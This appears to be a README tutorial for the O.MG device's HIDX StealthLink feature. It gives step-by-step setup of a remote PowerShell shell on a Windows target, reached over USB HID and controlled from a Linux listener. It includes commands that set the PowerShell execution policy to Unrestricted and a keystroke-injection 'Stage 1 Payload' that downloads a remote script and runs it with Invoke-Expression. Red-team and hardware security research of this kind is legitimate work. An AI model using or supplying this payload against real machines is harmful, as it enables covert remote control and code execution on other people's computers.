# HIDX StealthLink - Windows PowerShell Interactive Shell

- [HIDX StealthLink - Windows PowerShell Interactive Shell](#hidx-stealthlink---windows-powershell-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Configure Catcher Server](#2-configure-catcher-server)
  - [3. Configure O.MG Device](#3-configure-omg-device)
  - [4. Testing on Target Host](#4-testing-on-target-host)
  - [5. Connecting to the shell](#5-connecting-to-the-shell)

## 1. Getting Started
What you will need:
- A Linux "Catcher" server running Python3.
- A Windows "Target" host.
- A O.MG Elite Device running the the latest v3 Firmware.
- A Wireless Network accessible to both the O.MG Device and Linux "Catcher" server.

![image](https://github.com/O-MG/O.MG-Firmware/assets/68128502/9a8e1360-07b7-4320-ac05-a4054022877f)

## 2. Configure Catcher Server
Please ensure that you have a Linux server with Python3 installed, and connected to your network.

This will serve as our "Catcher" server.

You will need to have a minimal understanding of Linux and the Terminal.

Please note the IP Address of your Linux server, as you will need this later in Step 3.

You can get this via the command: `ip addr list`

Verify that your Linux server has Python3 installed, via the command: `python3 --version`

If your Linux server does not yet have Python3 installed, you may be able to install it via the command: `sudo apt install -y python3 python3-pip`

(Note: If this does not work, please review how to install software on your choice of Linux distribution.)

Download the following script to your server, via the command: `curl -O https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`

You may now start the server, via the command: `python3 stealthlink-client-universal.py 0.0.0.0 1234`

You should now see the following message to show the server has started: `Server Listening on 0.0.0.0:1234`

Later in Step 3, after the O.MG Device connects to your "Catcher" server, you should see a similar message to the following: `Client connected from: 192.168.1.151:9134`


## 3. Configure O.MG Device
Please ensure that you have an O.MG Elite Device running the the latest v3 Firmware. If you are not sure, please update your O.MG Device via the [WebFlasher](https://o-mg.github.io/WebFlasher/).

Connect to the WebUI of the O.MG Elite device, and click on the About button in the header bar of the page. 

First, you should configure your HIDX Settings.

Within the O.MG WebUI Header Bar, click on the Settings button, and then the USB button beneath.

Within the section: HIDX Settings:
- Enter the Linux "Catcher" server IP Address obtained in Step 2
- Enter the Server Port Number: 1234
- Click on the "HIDX AutoStart on Boot" button
- Click "Change Settings"

<img width="269" alt="omg-webui-settings-usb" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/8031c583-02f2-4680-b4b0-1f6614949156">



Second, you should configure your O.MG Device to connect via Station Mode to your Wireless Network.
- Within the Settings Menu, click on the NET button.
- Change the WiFi Mode to Station.
- Enter your Wireless Network's SSID and Password.
- Click "Change Settings"

<img width="269" alt="omg-webui-settings-net" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/30444d30-d21c-4efb-b1ef-862f06a3331b">


Your O.MG Device will now reboot, and will attempt to join your Wireless Network. At this point, on the Linux "Catcher" server, you should see a message in your Terminal similar to this: `Client connected from: 192.168.1.151:9134`


## 4. Testing on Target Host
For this step, we will manually setup the Target Host to get a feel for how everything should work. Later, we will automate this process with a payload. 

Please ensure that you have a Windows device with Administrator Privileges, and PowerShell installed.

Download the following script to your Downloads directory: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/powershell/win-hidshell.ps1`

Now, open PowerShell as Administrator, via:
- Press Start button
- type "PowerShell"
- Right click on the icon
- select "Run as Administrator"

Note: You may need to accept a UAC Prompt at this point.

Within the PowerShell Terminal, type the following command: `Set-ExecutionPolicy -ExecutionPolicy Unrestricted`

You should now see the following message:
```
Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"):
```
Press `Y`, and then `ENTER`.

Within the PowerShell window, enter the following:
```
cd ~/Downloads
Import-Module .\win-hidshell.ps1
HIDXShell
```

Now, you should see the following within your PowerShell Terminal window:
```
[?]Adding Binding...
[?]Searching for O.MG Device...
[+]Identified O.MG Device: \\?\HID#VID_D3C0&PID_D34D&MI_02#8&24F28F63&0&0000#{4d1e55b2-f16f-11cf-88cb-001111000030}
[+]Ready to receive commands...
```

Now, your Windows device has initiated a Remote Shell via the O.MG Device over USB, and can be accessed by returning to the Linux "Catcher" server.


## 5. Connecting to the Shell
Go back to the Linux "Catcher" server, and the Python3 terminal window.

You should now see the following:
```
!!!! Client connected from 192.168.1.151:9134
HIDX Shell (type '%quit' to exit)

$
```

You can now enter a command within this Terminal window, and it will execute on the Windows host.

```
$ ls
    Directory: C:\Users\kalani\Documents


Mode                 LastWriteTime         Length Name                                      
----                 -------------         ------ ----                                      
-a----         8/23/2023   2:41 PM           8033 win-hidshell.ps1       
```

## 6. Automating with a Stage 1 Payload
Now that you have the basics of HIDX Stealth Link working, lets replace all the manual setup on the Target Host by using a payload. This will be our "Stage 1 Payload" that starts the entire attack demonstration. 

First, you will need to host the .ps1 file on a publicly accessible URL. Update the example payload below by defining the #URL constant.

```
REM       HIDX_Stealth_Link_Remote_Access_PoC_IEX
REM       Version 1.0
REM       OS: Windows
REM       Author: 0iphor13
REM       Requirements: Firmware Version 3.0 minimum, Universal Python Listener, Activated HIDX

REM       HID based remote shell, executed via powershell.

REM Define the URL where you hosted your PoC
DEFINE #URL https://example.com/

REM Define Keymap below
DUCKY_LANG us
DELAY 2000
GUI r
DELAY 500
STRINGLN powershell -executionpolicy unrestricted
DELAY 1000
REM Calling HIDX poc via Invoke-Webrequest and execute it via Invoke-Expression
STRINGLN Invoke-WebRequest -UseBasicParsing -Uri "#URL" | iex;HIDXShell
```

## 7. Embedding into an Air-Gap-Ready Payload
Lets improve the Stage 1 Payload to execute on a Target that does not have internet access. This will achieve a fully air-gap capable payload. 

--- Coming Soon ---